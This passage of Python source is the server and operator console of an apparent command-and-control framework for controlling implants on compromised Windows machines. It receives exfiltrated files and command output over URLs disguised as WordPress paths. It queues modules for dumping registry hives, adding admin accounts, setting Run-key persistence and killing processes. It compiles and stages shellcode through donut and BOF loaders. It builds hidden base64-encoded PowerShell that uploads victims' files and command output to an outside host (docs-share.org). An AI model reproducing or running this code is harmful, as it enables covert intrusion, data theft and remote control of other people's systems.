                client_ip = self.client_address[0]
                is_partial_chunk = False
                post_seq = 0
                final = None
                session = None
                session_id = 'unknown'
                exfil_status_code = None
                exfil_status_map = {
                    'XBG': '[grey58]Exfil: [/grey58][plum2]connected[/plum2]',
                    'XOP': '[grey58]Exfil: [/grey58][red3]open failed![/red3]',
                    'XSZ': '[grey58]Exfil: [/grey58][red3]size rejected![/red3]',
                    'XAL': '[grey58]Exfil: [/grey58][red3]alloc failed![/red3]',
                    'XRD': '[grey58]Exfil: [/grey58][red3]read failed![/red3]',
                }
                with SESSION_LOCK:
                    session, _ = _resolve_results_session(client_ip, exfil_tag)
                    if session:
                        session.results_post_seq += 1
                        post_seq = session.results_post_seq
                        session_id = session.id
                        if file_name != 'unknown_file':
                            session.exfil_file_name = file_name
                        elif session.exfil_file_name:
                            file_name = session.exfil_file_name
                    if session:
                        if len(output) >= RESULTS_CHUNK_BYTES:
                            session.exfil_pending.extend(output)
                            is_partial_chunk = True
                        else:
                            pend = bytes(session.exfil_pending)
                            session.exfil_pending.clear()
                            final = pend + output
                            if file_name == 'unknown_file' and session.exfil_file_name:
                                file_name = session.exfil_file_name
                            session.exfil_file_name = None
                file_path = None
                if not is_partial_chunk and final is not None:
                    try:
                        maybe_code = final.decode('ascii')
                    except Exception:
                        maybe_code = None
                    if maybe_code in exfil_status_map:
                        exfil_status_code = maybe_code
                if session and not is_partial_chunk and final is not None and exfil_status_code is None:
                    download_dir = f"downloads/{session_id}"
                    if not os.path.exists(download_dir):
                        os.makedirs(download_dir)
                    file_path = _dedupe_output_path(download_dir, file_name)
                    with open(file_path, "wb") as f:
                        f.write(final)
                    if file_name == 'unknown_file':
                        log("[yellow][!] Exfil finalized with bad X-File-Name header; using fallback filename[/yellow]")
                    log(
                        f"[grey58][⊹] Exfiltrated: {file_name} -> {file_path} "
                        f"({len(final)} B)[/grey58]"
                    )
                if exfil_status_code is not None:
                    display = exfil_status_map[exfil_status_code]
                else:
                    display = (
                        f"[grey58]Exfiltrated:[/grey58] [plum2]{escape(file_name)}[/plum2] "
                        f"[grey58]({len(final) if final is not None else 0} B) ->[/grey58] "
                        f"[grey50]{escape(file_path) if file_path else '—'}[/grey50]"
                    )
                if session:
                    session.checkin()
                    if session.pending_task:
                        _, label = session.pending_task
                        session.pending_task = None
                        session.pending_task_announced = False
                        session.loaded_modules.add(label)
                    if not session.cmd_capable:
                        session.cmd_capable = True
                        session.loaded_modules.add('pipes')
                    if post_seq:
                        if is_partial_chunk:
                            buf_n = len(session.exfil_pending)
                            log(
                                f"[grey50][𝒊] exfil POST #{post_seq}: {content_length} B "
                                f"(chunk, {buf_n} B buffered)[/grey50]"
                            )
                        elif final is not None and exfil_status_code is not None:
                            log(
                                f"[grey50][𝒊] exfil POST #{post_seq}: {content_length} B "
                                f"(status {exfil_status_code})[/grey50]"
                            )
                        elif final is not None:
                            log(
                                f"[grey50][𝒊] exfil POST #{post_seq}: {content_length} B "
                                f"(final, {len(final)} B merged)[/grey50]"
                            )
                        else:
                            log(
                                f"[grey50][𝒊] exfil POST #{post_seq}: {content_length} B "
                                f"(empty final)[/grey50]"
                            )
                    if not is_partial_chunk and final is not None:
                        w = console.width
                        log(
                            f"\n[red3][♱] [/red3][grey58]OUT:[/grey58]\n[grey50]{'═' * w}[/grey50]\n{display}\n[grey50]{'═' * w}[/grey50]\n"
                        )
                    _pending_ui_sync(session)
                elif not is_partial_chunk and final is not None:
                    w = console.width
                    log(
                        f"\n[red3][♱] [/red3][grey58]OUT:[/grey58]\n[grey50]{'═' * w}[/grey50]\n{display}\n[grey50]{'═' * w}[/grey50]\n"
                    )
                self.send_response(200)
                self.send_header('Content-Type', 'text/plain')
                self.send_header('Content-Length', '0')
                self.send_header('Connection', 'keep-alive')
                self.end_headers()
            except Exception as e:
                if "violation of protocol" not in str(e):
                    log(f"[red][-] Exfil chunk failed: {e}[/red]")
            return

        result_tag = _extract_results_tag(self.path)
        if result_tag is not None:
            _debug_c2_request("POST", self.path, self.client_address[0], "results", result_tag, self.client_address[1])
            content_length = int(self.headers.get('Content-Length', 0))
            output = self.rfile.read(content_length) if content_length > 0 else b''
            try:
                decoded = output.decode('utf-8', errors='replace') if output else ''
            except Exception:
                decoded = str(output) if output else ''

            client_ip = self.client_address[0]
            is_structured = (
                self.path.startswith('/share/wp-content/themes')
                or self.path.startswith('/share/wp-content/plugins')
                or self.path == '/share/wp-content/blog'
                or self.path.startswith('/share/wp-content/blog/')
                or self.path.startswith('/share/wp-content/sites/')
            )
            is_partial_chunk = False
            post_seq = 0
            with SESSION_LOCK:
                session, _ = _resolve_results_session(client_ip, result_tag)
                if session:
                    session.results_post_seq += 1
                    post_seq = session.results_post_seq
                if session and not is_structured:
                    if decoded and len(decoded) >= RESULTS_CHUNK_BYTES:
                        session.cmd_output_pending = (session.cmd_output_pending or '') + decoded
                        is_partial_chunk = True
                    else:
                        pend = session.cmd_output_pending or ''
                        if pend or decoded:
                            decoded = pend + (decoded or '')
                        session.cmd_output_pending = ''
            display = decoded if decoded else 'N/A'
            pending_label = ''
            if session and session.pending_task:
                pending_label = (session.pending_task[1] or '').lower()
            if self.path.startswith('/share/wp-content/themes'):
                val = display.strip()
                if val == '1':
                    display = '[grey58]Token [/grey58][plum2]Elevated![/plum2]'
                elif val == '0':
                    display = '[grey58]Token [/grey58][plum2]Not Elevated[/plum2]'
                elif val == 'FLE1':
                    display = '[red3]Failed to open process token[/red3]'
                elif val == 'FLE2':
                    display = '[red3]Failed to get token information[/red3]'
            elif self.path.startswith('/share/wp-content/plugins'):
                val = display.strip()
                if 'logged-on' in self.path or pending_label in ('logged-in', 'logged-on'):
                    display = f'[grey58]Logged On: [/grey58]\n[plum2]{val}[/plum2]'
                elif 'proc-name' in self.path or pending_label in ('procname', 'proc-name'):
                    display = f'[grey58]Process: [/grey58][plum2]{val}[/plum2]'
                else:
                    display = f'[grey58]Implant PID: [/grey58][plum2]{val}[/plum2]'
            elif self.path.startswith('/share/wp-content/blog/exfil'):
                val = display.strip()
                status_map = {
                    'XBG': '[grey58]Exfil status: [/grey58][plum2]connected[/plum2]',
                    'XOP': '[grey58]Exfil status: [/grey58][red3]open failed[/red3]',
                    'XSZ': '[grey58]Exfil status: [/grey58][red3]size rejected[/red3]',
                    'XAL': '[grey58]Exfil status: [/grey58][red3]alloc failed[/red3]',
                    'XRD': '[grey58]Exfil status: [/grey58][red3]read failed[/red3]',
                    'XPF': '[grey58]Exfil status: [/grey58][red3]POST failed[/red3]',
                }
                display = status_map.get(
                    val,
                    f'[grey58]Exfil status: [/grey58][plum2]{val}[/plum2]',
                )
            elif self.path == '/share/wp-content/blog' or self.path.startswith('/share/wp-content/blog/'):
                val = display.strip()
                display = f'[grey58]Token user: [/grey58][plum2]{val}[/plum2]'
            elif self.path.startswith('/share/wp-content/sites/'):
                val = display.strip()
                display = f'[grey58]Hostname: [/grey58][plum2]{val}[/plum2]'
            if session:
                session.checkin()
                if session.pending_task:
                    _, label = session.pending_task
                    session.pending_task = None
                    session.pending_task_announced = False
                    session.loaded_modules.add(label)
                if not session.cmd_capable:
                    session.cmd_capable = True
                    session.loaded_modules.add('pipes')
                if decoded and not is_partial_chunk:
                    _apply_module_beacon_fields(session, self.path, decoded)
                    _parse_fingerprint(session, decoded)
                if session and not is_structured and post_seq:
                    if is_partial_chunk:
                        log(
                            f"[grey50][𝒊] results POST #{post_seq}: {content_length} B "
                            f"(chunk, {len(session.cmd_output_pending)} B buffered)[/grey50]"
                        )
                    elif decoded:
                        log(
                            f"[grey50][𝒊] results POST #{post_seq}: {content_length} B "
                            f"(final, {len(decoded)} B merged)[/grey50]"
                        )
                    else:
                        log(
                            f"[grey50][𝒊] results POST #{post_seq}: {content_length} B (empty body)[/grey50]"
                        )
                if not is_partial_chunk and decoded:
                    w = console.width
                    log(f"\n[red3][♱] [/red3][grey58]OUT:[/grey58]\n[grey50]{'═'*w}[/grey50]\n{display}\n[grey50]{'═'*w}[/grey50]\n")
                _pending_ui_sync(session)
            else:
                if decoded:
                    w = console.width
                    log(f"\n[red3][♱] [/red3][grey58]OUT:[/grey58]\n[grey50]{'═'*w}[/grey50]\n{display}\n[grey50]{'═'*w}[/grey50]\n")
            
            try:
                self.send_response(200)
                self.send_header('Content-Type', 'text/plain')
                self.send_header('Content-Length', '0')
                self.send_header('Connection', 'keep-alive')
                self.end_headers()
            except Exception:
                 pass
            return

        self.send_error(404, "Not found")

    def log_message(self, format, *args):
        pass

COMMANDS = ['mice', 'sessions', 'jobs', 'start', 'stop', 'serve', 'use', 'back', 'reset', 'drop', 'modules', 'bofs', 'bof', 'task', 'execasm', 'download', 'debug', 'help', 'terminate', 's', 'q', 'logo', 'clear']

class MouseLexer(Lexer):
    def lex_document(self, document):
        all_cmds = set(COMMANDS) | set(PRESETS.keys()) | set(MODULES.keys()) | set(BOFS.keys())
        session_ids = set(SESSIONS.keys())
        def get_line(lineno):
            line = document.lines[lineno]
            words = line.split(None, 1)
            if words and (words[0].lower() in all_cmds or words[0].lower() in session_ids):
                cmd_len = len(words[0])
                return [('class:cmd', line[:cmd_len]), ('', line[cmd_len:])]
            return [('', line)]
        return get_line

PT_STYLE = Style.from_dict({
    'cmd': '#87d3f8',
    'prompt': '#808080',
    'prompt-active': '#d70000',
})

def _get_prompt():
    global PROMPT_STYLE, _pending_frame
    color = '#d70000' if CURRENT_SESSION_ID else '#808080'
    fragments = []
    if CURRENT_SESSION_ID is not None:
        session = SESSIONS.get(CURRENT_SESSION_ID)
        if session is not None and _pending_n(session) > 0:
            frame = _PENDING_FRAMES[_pending_frame % len(_PENDING_FRAMES)]
            fragments.extend([
                ('fg:#5fd7ff', frame),
                ('', '\n'),
            ])
        d = session.display_id if session else CURRENT_SESSION_ID
        prompt_str = SESSION_PROMPT_TEMPLATE.format(d)
    else:
        prompt_str = BASE_PROMPT
    fragments.append((color, prompt_str))
    return FormattedText(fragments)

def command_input_thread():
    global PROMPT_STYLE, CURRENT_SESSION_ID, DEBUG_C2_PATHS, CA_BUNDLE_SERVING
    all_words = COMMANDS + list(PRESETS.keys()) + list(MODULES.keys()) + list(BOFS.keys())
    pt_completer = WordCompleter(all_words, ignore_case=True)
    C2Handler._pt_completer = pt_completer

    def _refresh_completer_words():
        pt_completer.words = (
            COMMANDS + list(PRESETS.keys()) + list(MODULES.keys()) + list(BOFS.keys())
            + [s.display_id for s in SESSIONS.values()]
        )

    session_pt = PromptSession(
        completer=pt_completer,
        lexer=MouseLexer(),
        style=PT_STYLE,
        complete_while_typing=False,
    )
    print()
    with patch_stdout(raw=True):
     while True:
        try:
            cmd = session_pt.prompt(_get_prompt).strip()

            if not cmd:
                continue

            parts = cmd.split()
            base_cmd = parts[0].lower()

            if base_cmd == 'q':
                console.print("\n[*] Shutting down...", style="grey50")
                os._exit(0)

            elif base_cmd == 'help':
                console.print("[grey74]  mice              - list mice[/]")
                console.print("[grey74]  jobs              - list listeners[/]")
                console.print("[grey74]  start <job>       - start listener by job id or name[/]")
                console.print("[grey74]  stop <job>        - stop listener by job id or name[/]")
                console.print(f"[grey74]  serve             - verify {CA_BUNDLE_FILE} is available for {CA_BUNDLE_ROUTE}[/]")
                console.print("[grey74]  use <token>       - select mouse (adj+noun id)[/]")
                console.print("[grey74]  back              - deselect mouse[/]")
                console.print("[grey74]  reset             - clear queues & fingerprint; new token (same IP)[/]")
                console.print("[grey74]  drop [token]      - remove a dead session from the list[/]")
                console.print("[grey74]  mode (raw/ps)     - get/set command mode[/]")
                console.print("[grey74]  modules           - list available modules[/]")
                console.print("[grey74]  task <file>       - queue a .bin file by path[/]")
                console.print("[grey74]  execasm [--remote] <exe> - donut .NET; --remote runs in cmd child (survives Environment.Exit)[/]")
                console.print("[grey74]  download <path>   - exfil a remote file[/]")
                console.print("[grey74]  debug [on/off/status] - toggle debug[/]")
                console.print(f"[grey74]  presets: {', '.join(sorted(PRESETS.keys()))}[/]")
                if MODULES:
                    console.print(f"[grey74]  modules: {', '.join(sorted(MODULES.keys()))}[/]")
                console.print("[grey74]  q                 - quit[/]")
                continue

            elif base_cmd in ('logo', 'clear'):
                os.system('cls' if os.name == 'nt' else 'clear')
                if base_cmd == 'logo' or base_cmd == 'l':
                    console.print(random.choice(banner_options), style="red3")
                continue

            elif base_cmd == 'mice' or base_cmd == 'sessions' or base_cmd == 's':
                table = Table(border_style="grey35", header_style="grey50")
                table.add_column("Token", style="red3", justify="center")
                table.add_column("Host", style="grey58")
                table.add_column("Domain", style="grey50")
                table.add_column("User", style="grey74")
                table.add_column("PID", style="plum2", justify="right")
                table.add_column("OS", style="grey58")
                table.add_column("Boot", style="grey50")
                table.add_column("Locale", style="grey74")
                table.add_column("IP", style="grey74")
                table.add_column("Tag", style="grey50")
                table.add_column("First", style="grey58")
                table.add_column("Last", style="sky_blue2")
                table.add_column("Loaded", style="grey50")
                def fmt_time(sec):
                    sec = int(sec)
                    if sec < 60: return f"{sec}s"
                    m, s = divmod(sec, 60)
                    if m < 60: return f"{m}m {s}s"
                    h, m = divmod(m, 60)
                    return f"{h}h {m}m"

                for s in SESSIONS.values():
                    first_seen = time.time() - s.first_seen
                    last_seen = time.time() - s.last_checkin
                    loaded = ' '.join(sorted(s.loaded_modules)) if s.loaded_modules else '-'
                    table.add_row(
                        s.display_id,
                        s.hostname or '-',
                        s.domain or '-',
                        s.user or '-',
                        s.pid or '-',
                        s.os or '-',
                        s.boot or '-',
                        s.locale or '-',
                        s.ip,
                        _display_pipe_tag(s.pipe_tag),
                        fmt_time(first_seen),
                        fmt_time(last_seen),
                        loaded,
                    )
                console.print(table)
                continue

            elif base_cmd == 'jobs':
                _show_jobs()
                continue

            elif base_cmd in ('start', 'stop'):
                if len(parts) < 2:
                    console.print(f"[-] Usage: {base_cmd} <job>", style="red3")
                    continue
                listener = _resolve_listener_ref(parts[1])
                if listener is None:
                    console.print(f"[-] Invalid job: {parts[1]}", style="red3")
                    continue
                ok, msg = _start_listener(listener) if base_cmd == 'start' else _stop_listener(listener)
                console.print(msg, style="grey50" if ok or '[𝒊]' in msg else "red3")
                continue

            elif base_cmd == 'serve':
                ca_bundle_path = _cwd_ca_bundle_path()
                if CA_BUNDLE_SERVING:
                    CA_BUNDLE_SERVING = False
                    console.print(
                        f"[𝒊] Stopped serving [grey58]{CA_BUNDLE_ROUTE}[/grey58]",
                        style="grey50",
                    )
                elif os.path.exists(ca_bundle_path):
                    CA_BUNDLE_SERVING = True
                    console.print(
                        f"[𝒊] Serving [sky_blue2]{ca_bundle_path}[/sky_blue2] at "
                        f"[grey58]https://{DOMAIN}{CA_BUNDLE_ROUTE}[/grey58]",
                        style="grey50",
                    )
                else:
                    console.print(
                        f"[-] {CA_BUNDLE_FILE} not found in current directory: {os.getcwd()}",
                        style="red3",
                    )
                continue

            elif base_cmd == 'use':
                if len(parts) > 1:
                    tid = parts[1].lower()
                    if tid in SESSIONS:
                        CURRENT_SESSION_ID = tid
                        d = SESSIONS[tid].display_id
                        console.print(f"[grey58]\n ╰› {d}\n[/grey58]")
                        _pending_ui_sync(SESSIONS[tid])
                    else:
                        console.print("[-] Invalid session token", style="red3")
                else:
                    console.print("[-] Usage: use <token>", style="red3")
                continue

            elif base_cmd == 'back':
                CURRENT_SESSION_ID = None
                _pending_ui_clear()
                continue

            elif base_cmd == 'debug':
                arg = parts[1].lower() if len(parts) > 1 else 'toggle'
                if arg in ('on', '1', 'true'):
                    DEBUG_C2_PATHS = True
                elif arg in ('off', '0', 'false'):
                    DEBUG_C2_PATHS = False
                elif arg == 'status':
                    pass
                elif arg == 'toggle':
                    DEBUG_C2_PATHS = not DEBUG_C2_PATHS
                else:
                    console.print("[-] Usage: debug [on|off|status]", style="red3")
                    continue
                state = 'on' if DEBUG_C2_PATHS else 'off'
                console.print(f"[𝒊] Debug: {state}", style="grey50")
                continue

            elif base_cmd == 'reset':
                if CURRENT_SESSION_ID is None:
                    console.print("[-] No session selected.", style="red3")
                    continue
                old_id = CURRENT_SESSION_ID
                session = SESSIONS[old_id]
                ip = session.ip

                def _unlink_ephemeral_task(path):
                    if not path or not os.path.isfile(path):
                        return
                    try:
                        real = os.path.realpath(path)
                        tdir = os.path.realpath(tempfile.gettempdir())
                        if real.startswith(tdir) and os.path.basename(path).startswith("tmp"):
                            os.unlink(path)
                    except OSError:
                        pass

                for path in list(session.task_queue):
                    _unlink_ephemeral_task(path)
                if session.pending_task:
                    _unlink_ephemeral_task(session.pending_task[0])

                sid, disp = _alloc_session_id()
                new_sess = Session(sid, ip, disp)
                del SESSIONS[old_id]
                SESSIONS[sid] = new_sess
                CURRENT_SESSION_ID = sid
                _refresh_completer_words()
                console.print(
                    f"[𝒊] Reset: cleared queues and fingerprint; {old_id} → {disp} ({sid})",
                    style="grey50",
                )
                _pending_ui_sync(new_sess)
                continue

            elif base_cmd == 'drop' or base_cmd == 'd':
                if len(parts) > 1:
                    tid = parts[1].lower()
                elif CURRENT_SESSION_ID is not None:
                    tid = CURRENT_SESSION_ID
                else:
                    console.print("[-] Usage: drop <token>", style="red3")
                    continue

                if tid not in SESSIONS:
                    console.print("[-] Invalid session token", style="red3")
                    continue

                dropped = SESSIONS[tid]
                del SESSIONS[tid]

                if CURRENT_SESSION_ID == tid:
                    CURRENT_SESSION_ID = None
                    _pending_ui_clear()

                _refresh_completer_words()
                console.print(
                    f"[𝒊] Dropped session: {dropped.display_id} ({tid})",
                    style="grey50",
                )
                continue

            elif base_cmd == 'modules':
                load_modules()
                _refresh_completer_words()
                if not MODULES:
                    console.print("[-] No modules found in modules/", style="red3")
                else:
                    table = Table(border_style="grey35", header_style="grey50")
                    table.add_column("Module", style="sky_blue2")
                    table.add_column("Binary", style="grey74")
                    table.add_column("Size", style="grey58", justify="right")
                    table.add_column("Description", style="grey58")
                    DATA_MODULES = ['pid', 'hostname', 'tokeninfo', 'whoami', 'exfil']
                    ADMIN_MODULES = ['dumphives', 'newadmin', 'runkey']
                    KILL_MODULES = ['kill', 'killall', 'shutdown']
                    UTIL_MODULES = ['pipes', 'stomp', 'logged-in', 'procname']
                    priority = [n for n in (DATA_MODULES + ADMIN_MODULES + KILL_MODULES + UTIL_MODULES) if n in MODULES]
                    for name in priority + sorted(set(MODULES.keys()) - set(priority)):
                        path = MODULES[name]
                        sz = os.path.getsize(path)
                        desc = MODULE_DESC.get(name, '')
                        style = "sky_blue2"
                        if name in DATA_MODULES:
                            style = "plum2"
                        elif name in ADMIN_MODULES:
                            style = "light_goldenrod1"
                        elif name in KILL_MODULES:
                            style = "red3"
                        elif name in UTIL_MODULES:
                            style = "grey93"

                        table.add_row(f"[{style}]{name}[/{style}]", os.path.basename(path), f"{sz} bytes", desc)
                    console.print(table)
                continue

            elif base_cmd == 'bofs':
                load_bofs()
                _refresh_completer_words()
                if not BOFS:
                    console.print("[-] No BOFs found in bofs/", style="red3")
                else:
                    table = Table(border_style="grey35", header_style="grey50")
                    table.add_column("Name", style="sky_blue2")
                    table.add_column("File", style="grey74")
                    table.add_column("Size", style="grey58", justify="right")
                    for name, path in sorted(BOFS.items()):
                        sz = os.path.getsize(path)
                        table.add_row(name, os.path.basename(path), f"{sz} bytes")
                    console.print(table)
                continue

            elif base_cmd == 'mode':
                if CURRENT_SESSION_ID is None:
                    console.print("[-] No session selected.", style="red3")
                    continue
                session = SESSIONS[CURRENT_SESSION_ID]
                if len(parts) > 1:
                    new_mode = parts[1].lower()
                    if new_mode in ('raw', 'ps'):
                        session.mode = new_mode
                        console.print(f"[⊹] Mode set to: {new_mode}", style="sky_blue2")
                    else:
                        console.print("[-] Invalid mode. Use 'raw' or 'ps'", style="red3")
                else:
                    console.print(f"[*] Current mode: {session.mode}", style="grey74")
                continue

            if base_cmd in SESSIONS:
                tid = base_cmd
                CURRENT_SESSION_ID = tid
                d = SESSIONS[tid].display_id
                console.print(f"[grey58]\n ╰› {d}\n[/grey58]")
                _pending_ui_sync(SESSIONS[tid])
                continue

            if CURRENT_SESSION_ID is None:
                console.print("[-] No session selected.", style="red3")
                continue

            session = SESSIONS[CURRENT_SESSION_ID]

            if base_cmd in MODULES:
                if base_cmd == 'pipes' and (base_cmd in session.loaded_modules or session.cmd_capable):
                    console.print(f"[grey50][*] {base_cmd} already loaded[/grey50]")
                else:
                    mod_path = MODULES[base_cmd]
                    session.task_queue.append(mod_path)
                    console.print(f"[𝒊] Queued module: {base_cmd}", style="grey50")
                    _pending_ui_sync(session)
                continue

            if base_cmd == 'terminate':
                mod_path = MODULES.get('kill')
                if not mod_path:
                    load_modules()
                    mod_path = MODULES.get('kill')
                if not mod_path:
                    console.print("[-] kill.bin not found in modules/", style="red3")
                    continue
                session.task_queue.insert(0, mod_path)
                session.pending_label = 'terminate'
                console.print("[𓉸] Queued kill signal", style="grey50")
                _pending_ui_sync(session)
                continue

            if base_cmd in PRESETS:
                preset_cmd = PRESETS[base_cmd]
                args = cmd[len(parts[0]):].strip()
                if args:
                    preset_cmd = f"{preset_cmd} {args}"
                session.cmd_queue.append(preset_cmd)
                console.print(f"[𝒊] Queued: {base_cmd}", style="grey50")
                _pending_ui_sync(session)
                continue

            if base_cmd == 'execasm':
                rest = parts[1:]
                remote = False
                if rest and rest[0].lower() == '--remote':
                    remote = True
                    rest = rest[1:]
                if len(rest) < 1:
                    console.print(
                        "[-] Usage: execasm [--remote] <file.exe> [args...]  (paths under /tools/)",
                        style="red3",
                    )
                else:
                    local_exe, exe_path = _execasm_resolve_tool(rest[0])
                    asm_params = ' '.join(rest[1:]) if len(rest) > 1 else ''
                    if local_exe is None:
                        tools_hint = os.path.join(_MOUSE_DIR, 'tools')
                        console.print(
                            f"[-] File not found for {exe_path} (try {tools_hint}/ or /tools/)",
                            style="red3",
                        )
                    else:
                        import subprocess, tempfile
                        donut_dir = os.path.join(_MOUSE_DIR, 'helpers', 'server', 'generate')
                        tmp_bin = tempfile.mktemp(suffix='.bin')
                        tmp_staged = tempfile.mktemp(suffix='.bin')
                        try:
                            donut_cmd = ['go', 'run', 'donut.go', local_exe, tmp_bin, '--arch', 'x64']
                            if asm_params:
                                donut_cmd += ['--params', asm_params]
                            r = subprocess.run(donut_cmd, capture_output=True, text=True, cwd=donut_dir)
                            if r.returncode != 0 or not os.path.exists(tmp_bin):
                                console.print(f"[-] donut failed: {r.stderr.strip()}", style="red3")
                            else:
                                payload = open(tmp_bin, 'rb').read()
                                os.unlink(tmp_bin)
                                tag = b'\xfb' if remote else b'\xfd'
                                total_staged = 5 + len(payload)
                                if total_staged > _EXECASM_MAX_STAGED:
                                    console.print(
                                        f"[-] Donut payload too large ({total_staged} bytes wire); max {_EXECASM_MAX_STAGED} (~256 MiB staged).",
                                        style="red3",
                                    )
                                else:
                                    staged = tag + struct.pack("<I", total_staged) + payload
                                    with open(tmp_staged, 'wb') as f:
                                        f.write(staged)
                                    session.task_queue.append(tmp_staged)
                                    label = f"{exe_path} {asm_params}".strip()
                                    session.pending_label = label
                                    mode = 'execasm-remote' if remote else 'execasm'
                                    console.print(
                                        f"[𝒊] Queued {mode}: {label} ({total_staged} bytes staged)",
                                        style="grey50",
                                    )
                                    if remote:
                                        console.print(
                                            "[grey58]  Remote: donut runs in a suspended cmd child; output is capped like other pipe captures.[/grey58]",
                                        )
                                    else:
                                        console.print(
                                            "[grey58]  In-process: if the assembly calls Environment.Exit, the beacon process exits. Use execasm --remote.[/grey58]",
                                        )
                                    _pending_ui_sync(session)
                        except FileNotFoundError:
                            console.print("[-] go not found in PATH", style="red3")

            elif base_cmd == 'bof':
                rest = parts[1:]
                if len(rest) < 1:
                    console.print(
                        "[-] Usage: bof <file.o> [funcname] [str:v|wstr:v|int:v|short:v|bin:hex ...]",
                        style="red3",
                    )
                else:
                    bof_path = BOFS.get(rest[0].lower()) or _resolve_bof_file(rest[0])
                    has_funcname = len(rest) > 1 and ':' not in rest[1]
                    funcname  = rest[1] if has_funcname else 'go'
                    arg_parts = rest[2:] if has_funcname else rest[1:]
                    if bof_path is None:
                        console.print(f"[-] BOF not found: {rest[0]}", style="red3")
                    else:
                        import subprocess, tempfile
                        bof_bytes = open(bof_path, 'rb').read()
                        arg_blob  = _pack_bof_args(arg_parts)

                        bof_c_array = ', '.join(f'0x{b:02x}' for b in bof_bytes)
                        arg_c_array = ', '.join(f'0x{b:02x}' for b in arg_blob) if arg_blob else '0x00'
                        embed_h = (
                            f'static const unsigned char _bof_bytes[] = {{{bof_c_array}}};\n'
                            f'static const int _bof_size = {len(bof_bytes)};\n'
                            f'static const char _bof_funcname[] = "{funcname}";\n'
                            f'static const unsigned char _bof_args[] = {{{arg_c_array}}};\n'
                            f'static const int _bof_args_size = {len(arg_blob)};\n'
                        )

                        coffload_dir = os.path.join(_MOUSE_DIR, 'bofs', 'COFFload')
                        bof_runner_src = os.path.join(_MOUSE_DIR, 'bofs', 'bof_runner', 'bof_runner.c')
                        tmp_embed  = tempfile.mktemp(suffix='.h')
                        tmp_dll    = tempfile.mktemp(suffix='.dll')
                        tmp_bin    = tempfile.mktemp(suffix='.bin')
                        tmp_staged = tempfile.mktemp(suffix='.bin')
                        try:
                            with open(tmp_embed, 'w') as f:
                                f.write(embed_h)

                            gcc_cmd = [
                                'x86_64-w64-mingw32-gcc',
                                '-shared', '-o', tmp_dll,
                                bof_runner_src,
                                os.path.join(coffload_dir, 'COFFLoader.c'),
                                os.path.join(coffload_dir, 'beacon_compatibility.c'),
                                '-I', coffload_dir,
                                '-DBOF_EMBEDDED',
                                '-include', tmp_embed,
                                '-Wall', '-O2', '-s',
                            ]
                            r = subprocess.run(gcc_cmd, capture_output=True, text=True)
                            if r.returncode != 0:
                                console.print(f"[-] Compile failed:\n{r.stderr.strip()}", style="red3")
                            else:
                                donut_dir = os.path.join(_MOUSE_DIR, 'helpers', 'server', 'generate')
                                donut_cmd = [
                                    'go', 'run', 'donut.go',
                                    tmp_dll, tmp_bin,
                                    '--arch', 'x64',
                                ]
                                r = subprocess.run(donut_cmd, capture_output=True, text=True, cwd=donut_dir)
                                if r.returncode != 0 or not os.path.exists(tmp_bin):
                                    console.print(f"[-] donut failed: {r.stderr.strip()}", style="red3")
                                else:
                                    payload      = open(tmp_bin, 'rb').read()
                                    total_staged = 5 + len(payload)
                                    if total_staged > _EXECASM_MAX_STAGED:
                                        console.print(
                                            f"[-] Payload too large ({total_staged} bytes)",
                                            style="red3",
                                        )
                                    else:
                                        staged = b'\xfb' + struct.pack('<I', total_staged) + payload
                                        with open(tmp_staged, 'wb') as f:
                                            f.write(staged)
                                        session.task_queue.append(tmp_staged)
                                        label = os.path.basename(bof_path)
                                        session.pending_label = f"bof:{label}"
                                        console.print(
                                            f"[𝒊] Queued bof: {label} ({total_staged} bytes)",
                                            style="grey50",
                                        )
                                        _pending_ui_sync(session)
                        except FileNotFoundError as e:
                            console.print(f"[-] Tool not found: {e}", style="red3")
                        finally:
                            for p in (tmp_embed, tmp_dll, tmp_bin):
                                if os.path.exists(p):
                                    os.unlink(p)

            elif base_cmd == 'task':
                if len(cmd) > 5:
                    task_file = cmd[5:].strip()
                    session.task_queue.append(task_file)
                    console.print(f"[𝒊] Queued task: {task_file}", style="grey50")
                    _pending_ui_sync(session)
                else:
                    console.print("[-] Usage: task <filename>", style="red3")

            elif base_cmd == 'download':
                if len(parts) > 1:
                    remote_path = cmd[9:].strip()
                    raw_ps = (
                        f'[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {{$true}}; '
                        f'try {{ [System.Net.ServicePointManager]::SecurityProtocol = [System.Net.SecurityProtocolType]::Tls12 }} catch {{}}; '
                        f'$p="{remote_path}"; '
                        f'$b=[System.IO.File]::ReadAllBytes($p); '
                        f'$wc=New-Object System.Net.WebClient; '
                        f'$wc.Headers.Add("X-File-Name", [System.IO.Path]::GetFileName($p)); '
                        f'$wc.UploadData("https://{DOMAIN}{UPLOAD_PATH}", $b)'
                    )
                    encoded_cmd = base64.b64encode(raw_ps.encode('utf-16le')).decode('utf-8')
                    ps_cmd = f'powershell -nop -w hidden -enc {encoded_cmd}'
                    session.cmd_queue.append(ps_cmd)
                    console.print(f"[𝒊] Queued download: {remote_path}", style="grey58")
                    _pending_ui_sync(session)
                else:
                    console.print("[-] Usage: download <remote_path>", style="red3")

            else:
                if session.mode == 'raw':
                    session.cmd_queue.append(cmd)
                    console.print(f"[𝒊] Queued: {escape(cmd)}", style="grey58")
                    _pending_ui_sync(session)
                else:
                    raw_ps = f'[System.Net.ServicePointManager]::Expect100Continue = $false; $o=({cmd} *>&1 | Out-String); if ([string]::IsNullOrEmpty($o)) {{ $o = " " }}; $b=[System.Text.Encoding]::UTF8.GetBytes($o); iwr https://docs-share.org///results -UseBasicParsing -Method POST -Body $b'
                    encoded_cmd = base64.b64encode(raw_ps.encode('utf-16le')).decode('utf-8')
                    ps_cmd = f'powershell -nop -w hidden -enc {encoded_cmd}'
                    session.cmd_queue.append(ps_cmd)
                    console.print(f"[𝒊] Queued: {escape(cmd)}", style="grey58")
                    _pending_ui_sync(session)

        except EOFError:
            break
        except KeyboardInterrupt:
            console.print(f"\n[*] Stopping...", style="red3")
            os._exit(0)

class C2Server(http.server.ThreadingHTTPServer):
    allow_reuse_address = True
    daemon_threads = True

    def get_request(self):
        try:
            return super().get_request()
        except ssl.SSLError as e:
            log(f"[grey39][*] TLS error during accept: {e}[/grey39]")
            raise

    def handle_error(self, request, client_address):
        exc = sys.exc_info()[1]
        if isinstance(exc, ssl.SSLError):
            return
        super().handle_error(request, client_address)

def _make_ssl_context(cert, key):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    ctx.set_ciphers('DEFAULT:@SECLEVEL=1')
    ctx.check_hostname = False
